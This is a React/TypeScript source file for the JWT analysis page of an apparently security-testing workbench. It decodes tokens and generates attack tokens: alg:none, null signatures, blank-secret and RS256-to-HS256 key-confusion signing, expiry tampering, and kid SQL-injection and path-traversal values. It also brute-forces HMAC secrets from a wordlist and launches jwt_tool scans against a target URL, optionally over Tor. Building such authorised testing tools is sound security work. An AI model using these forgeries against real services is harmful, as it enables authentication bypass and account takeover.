import { useEffect, useRef, useState } from 'react'
import { useMutation, useQuery } from '@tanstack/react-query'
import { useLocation, useNavigate, useParams } from 'react-router-dom'
import { OptionsMenu } from '../../components/OptionsMenu'
import { api } from '../../api/client'
import { JwtSigner } from './JwtSigner'
import { TorToggle } from '../settings/TorToggle'

const b64url = (bytes: Uint8Array) => { let binary = ''; bytes.forEach(byte => { binary += String.fromCharCode(byte) }); return btoa(binary).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '') }
const b64text = (value: string) => b64url(new TextEncoder().encode(value))
function decodeBytes(value: string) { const normalized = value.replace(/-/g, '+').replace(/_/g, '/').padEnd(Math.ceil(value.length / 4) * 4, '='); const binary = atob(normalized); return Uint8Array.from(binary, char => char.charCodeAt(0)) }
function decodeJson(value: string): unknown { return JSON.parse(new TextDecoder().decode(decodeBytes(value))) }
function pretty(value: unknown) { return JSON.stringify(value, null, 2) }
async function hs256(header: string, payload: string, secret: string) { const key = await crypto.subtle.importKey('raw', new TextEncoder().encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']); const signature = await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(`${header}.${payload}`)); return `${header}.${payload}.${b64url(new Uint8Array(signature))}` }

export function JwtPage() {
  const { projectId: routeProjectId } = useParams()
  const [selectedProject,setSelectedProject] = useState(()=>localStorage.getItem('awe-jwt-project')||'')
  const projectId = routeProjectId || selectedProject
  const projects = useQuery({queryKey:['projects'],queryFn:api.listProjects,enabled:!routeProjectId})
  const location = useLocation(), navigate = useNavigate()
  const incoming = (location.state as { token?: string } | null)?.token
  const signerDialog = useRef<HTMLDialogElement>(null)
  const [signerRevision, setSignerRevision] = useState(0)
  const [token, setToken] = useState(() => incoming || localStorage.getItem('awe-jwt-token') || '')
  const [header, setHeader] = useState('')
  const [payload, setPayload] = useState('')
  const [signature, setSignature] = useState('')
  const [hPart, setHPart] = useState(''); const [pPart, setPPart] = useState(''); const [sigPart, setSigPart] = useState('')
  const [error, setError] = useState(''); const [output, setOutput] = useState(''); const [resultToken, setResultToken] = useState('')
  const [secret, setSecret] = useState(() => localStorage.getItem('awe-jwt-secret') || '')
  const [pubkey, setPubkey] = useState(() => localStorage.getItem('awe-jwt-pubkey') || '')
  const [kid, setKid] = useState("' OR 1=1--"); const [kidSecret, setKidSecret] = useState('')
  const [wordlist, setWordlist] = useState(''); const [scanUrl, setScanUrl] = useState(''); const [cookie, setCookie] = useState('jwt'); const [scanHeader, setScanHeader] = useState('Authorization: Bearer'); const [scanMode, setScanMode] = useState('decode')
  const wordlistRef = useRef<HTMLInputElement>(null)
  const scan = useMutation({ mutationFn: () => api.scanJwt({ token: token.trim(), url: scanUrl.trim(), cookie, header: scanHeader, mode: scanMode }, projectId), onSuccess: data => setOutput(old => `${old}\n[jwt_tool]\n${data.output}`.trim()) })

  useEffect(() => { localStorage.setItem('awe-jwt-token', token); localStorage.setItem('awe-jwt-secret', secret); localStorage.setItem('awe-jwt-pubkey', pubkey); localStorage.setItem('awe-jwt-header', header); localStorage.setItem('awe-jwt-payload', payload) }, [token, secret, pubkey, header, payload])
  useEffect(() => { if (!incoming && token.trim()) { parseToken(); const savedHeader = localStorage.getItem('awe-jwt-header'); const savedPayload = localStorage.getItem('awe-jwt-payload'); if (savedHeader) setHeader(savedHeader); if (savedPayload) setPayload(savedPayload) } }, [])
  useEffect(() => {
    if (typeof incoming !== 'string' || !incoming) return
    setToken(incoming); setOutput(''); setResultToken(''); parseToken(incoming)
    navigate(location.pathname + location.search + location.hash, { replace: true, state: null })
  }, [incoming, location.key])
  function parseToken(value = token) {
    try {
      const parts = value.trim().split('.')
      if (parts.length < 2 || parts.length > 3) throw new Error('JWT must have two or three dot-separated segments')
      const decodedHeader = decodeJson(parts[0]); const decodedPayload = decodeJson(parts[1])
      setHeader(pretty(decodedHeader)); setPayload(pretty(decodedPayload)); setSignature(parts[2] ? Array.from(decodeBytes(parts[2])).map(byte => byte.toString(16).padStart(2, '0')).join('') : '')
      setHPart(parts[0]); setPPart(parts[1]); setSigPart(parts[2] || ''); setError(''); setOutput(old => `${old}\nParsed JWT · alg=${(decodedHeader as { alg?: string }).alg || '?'} · ${parts[2] ? 'signed' : 'unsigned'}`.trim())
    } catch (caught) { setError(caught instanceof Error ? caught.message : 'Invalid JWT') }
  }
  function clear() { setSignerRevision(value => value + 1); setToken(''); setHeader(''); setPayload(''); setSignature(''); setHPart(''); setPPart(''); setSigPart(''); setResultToken(''); setOutput(''); setError('') }
  function requireParsed() { if (!hPart || !pPart) { setOutput(old => `${old}\nParse a JWT token first.`.trim()); return false } return true }
  function currentParts() { let h = hPart; let p = pPart; try { h = b64text(JSON.stringify(JSON.parse(header))); } catch { setOutput(old => `${old}\nHeader is not valid JSON.`.trim()) } try { p = b64text(JSON.stringify(JSON.parse(payload))); } catch { setOutput(old => `${old}\nPayload is not valid JSON.`.trim()) } return { h, p } }
  function headerWith(overrides: Record<string, unknown>) { try { const next = { ...(JSON.parse(header) as Record<string, unknown>), ...overrides }; return b64text(JSON.stringify(next)) } catch { return hPart } }
  function emit(label: string, value: string, note = '') { setResultToken(value); setOutput(old => `${old}\n\n[${label}]\n${value}${note ? `\n${note}` : ''}`.trim()) }
  function algNone() { if (!requireParsed()) return; const { p } = currentParts(); emit('alg:none · CVE-2015-2951', `${headerWith({ alg: 'none' })}.${p}.`, 'Signature stripped; test only systems you are authorised to assess.') }
  function nullSignature() { if (!requireParsed()) return; const { h, p } = currentParts(); emit('Null signature · CVE-2020-28042', `${h}.${p}.${b64url(new Uint8Array(32))}`) }
  async function sign(secretValue: string, label: string, overrides: Record<string, unknown> = {}) { if (!requireParsed()) return; const { p } = currentParts(); const result = await hs256(headerWith({ alg: 'HS256', ...overrides }), p, secretValue); emit(label, result) }
  function tamper(preset: string) { if (!requireParsed()) return; try { const obj = JSON.parse(payload) as Record<string, unknown>; const now = Math.floor(Date.now() / 1000); if (preset === '+24h') obj.exp = now + 86400; if (preset === '+30d') obj.exp = now + 2592000; if (preset === '+1yr') obj.exp = now + 31536000; if (preset === 'max') obj.exp = 9999999999; if (preset === 'remove_exp') delete obj.exp; if (preset === 'remove_nbf') delete obj.nbf; if (preset === 'now_iat') obj.iat = now; setPayload(pretty(obj)); setOutput(old => `${old}\nTimestamp payload updated (${preset}); re-sign to generate a token.`.trim()) } catch { setOutput(old => `${old}\nPayload is not valid JSON.`.trim()) } }
  async function bruteForce(file: File) { if (!requireParsed() || !sigPart) { setOutput(old => `${old}\nA signed JWT is required for brute force.`.trim()); return } const { p } = currentParts(); const candidates = (await file.text()).split(/\r?\n/).map(line => line.trim()).filter(Boolean); for (let index = 0; index < candidates.length; index += 1) { const candidate = candidates[index]; const generated = await hs256(hPart, p, candidate); if (generated.split('.')[2] === sigPart) { emit('Brute force · secret found', generated, `Secret: ${candidate}`); return } if (index % 500 === 0) setOutput(old => `${old}\nTried ${index.toLocaleString()} candidates…`.trim()) } setOutput(old => `${old}\nBrute force complete; no secret found.`.trim()) }
  function copy(value: string) { if (value) void navigator.clipboard.writeText(value) }
  const attackButton = (label: string, action: () => void, className = '') => <button className={className} onClick={action}>{label}</button>
  return <main className="page feature-page jwt-page"><header className="page-header"><div><p className="eyebrow">Token analysis and attack workbench</p><h1>JWT Analyzer</h1><p className="muted">Decode, edit, sign, tamper, and run authorised JWT security checks locally or with jwt_tool.</p></div></header>
    {!routeProjectId&&<label>Testing project<select value={selectedProject} onChange={event=>{setSelectedProject(event.target.value);localStorage.setItem('awe-jwt-project',event.target.value)}}><option value="">Choose a project for network tests</option>{projects.data?.map(project=><option key={project.id} value={project.id}>{project.name}</option>)}</select></label>}<section className="panel jwt-toolbar"><TorToggle projectId={projectId||''} scope="jwt" label="JWT" disabled={scan.isPending}/><input aria-label="JWT input token" value={token} onChange={event => setToken(event.target.value)} onKeyDown={event => { if (event.key === 'Enter') parseToken() }} placeholder="Paste JWT token here…" spellCheck={false}/><button onClick={() => parseToken()}>Parse</button><OptionsMenu label="JWT options"><button onClick={() => signerDialog.current?.showModal()}>Sign edited JWT</button><button onClick={clear}>Clear</button><button onClick={() => copy(output)}>Copy output</button><button onClick={() => copy(resultToken)}>Copy token</button></OptionsMenu></section>{error && <p className="error">{error}</p>}
    <section className="jwt-workbench"><div className="jwt-panes"><article className="panel jwt-pane"><header>HEADER</header><textarea aria-label="JWT header JSON" value={header} onChange={event => setHeader(event.target.value)} spellCheck={false}/></article><article className="panel jwt-pane"><header>PAYLOAD <small>editable</small></header><textarea aria-label="JWT payload JSON" value={payload} onChange={event => setPayload(event.target.value)} spellCheck={false}/></article><article className="panel jwt-pane jwt-signature"><header>SIGNATURE</header><pre>{signature || 'Unsigned'}</pre></article></div>
      <aside className="panel jwt-attacks"><h3>Attacks</h3>{attackButton('alg:none · CVE-2015-2951', algNone, 'jwt-danger')}{attackButton('Null signature · CVE-2020-28042', nullSignature, 'jwt-danger')}{attackButton('Blank password · CVE-2019-20933', () => void sign('', 'Blank password · HS256'), 'jwt-danger')}<h4>Sign HS256</h4><input value={secret} onChange={event => setSecret(event.target.value)} placeholder="HMAC secret"/><button onClick={() => void sign(secret, 'HS256 re-sign')}>Sign with secret ▶</button><h4>RS256 → HS256 confusion</h4><textarea value={pubkey} onChange={event => setPubkey(event.target.value)} placeholder="RSA public key PEM"/><button onClick={() => void sign(pubkey, 'RS256 → HS256 key confusion')}>Use public key ▶</button><h4>Timestamp tamper</h4><div className="jwt-button-row">{['+24h', '+30d', '+1yr', 'max'].map(value => attackButton(value, () => tamper(value), 'jwt-warn'))}</div><div className="jwt-button-row">{['remove_exp', 'remove_nbf', 'now_iat'].map(value => attackButton(value.replace('_', ' '), () => tamper(value)))}</div><h4>kid header attacks</h4><input value={kid} onChange={event => setKid(event.target.value)} placeholder="kid value"/><input value={kidSecret} onChange={event => setKidSecret(event.target.value)} placeholder="Signing secret (blank = empty)"/><div className="jwt-button-row">{attackButton('SQL inject', () => void sign(kidSecret, 'kid SQL injection', { kid: "' OR 1=1--" }), 'jwt-danger')}{attackButton('Traversal', () => void sign('', 'kid path traversal', { kid: '../../dev/null' }), 'jwt-danger')}{attackButton('Custom kid', () => void sign(kidSecret, 'Custom kid', { kid }), 'jwt-danger')}</div><h4>Brute force</h4><input ref={wordlistRef} hidden type="file" accept=".txt" onChange={event => { const file = event.target.files?.[0]; if (file) { setWordlist(file.name); void bruteForce(file) } }}/><button onClick={() => wordlistRef.current?.click()}>Select wordlist{wordlist ? ` · ${wordlist}` : ''}</button><h4>jwt_tool Docker scan</h4><input value={scanUrl} onChange={event => setScanUrl(event.target.value)} placeholder="Target URL (optional)"/><div className="jwt-inline-fields"><input value={cookie} onChange={event => setCookie(event.target.value)} placeholder="Cookie name"/><input value={scanHeader} onChange={event => setScanHeader(event.target.value)} placeholder="Authorization: Bearer"/></div><select value={scanMode} onChange={event => setScanMode(event.target.value)}><option value="decode">decode only</option><option value="pb">pb · Playbook</option><option value="at">at · All tests</option><option value="er">er · Error responses</option><option value="as">as · Alg switch</option><option value="rs">rs · RS/HS switch</option><option value="ki">ki · Key injection</option></select><button className="jwt-success" disabled={scan.isPending||!token.trim()} onClick={() => scan.mutate()}>{scan.isPending ? 'Running…' : '▶ Run jwt_tool'}</button></aside></section>
    <section className="jwt-output panel"><header><b>Output</b><button onClick={() => setOutput('')}>Clear</button></header><pre>{output || 'Parse a token and run an operation.'}</pre>{resultToken && <div className="jwt-result-token"><label>Last generated token</label><input readOnly value={resultToken}/><button onClick={() => copy(resultToken)}>Copy</button></div>}</section>
    <dialog ref={signerDialog} className="jwt-sign-dialog" aria-labelledby="jwt-sign-dialog-title" onClick={event => { if (event.target === event.currentTarget) signerDialog.current?.close() }}><JwtSigner key={signerRevision} header={header} payload={payload} onGenerated={(value, nextHeader) => { setHeader(nextHeader); emit('Signed compact JWT', value) }} onUse={value => { setToken(value); parseToken(value); signerDialog.current?.close() }} onClose={() => signerDialog.current?.close()} /></dialog>
  </main>
}
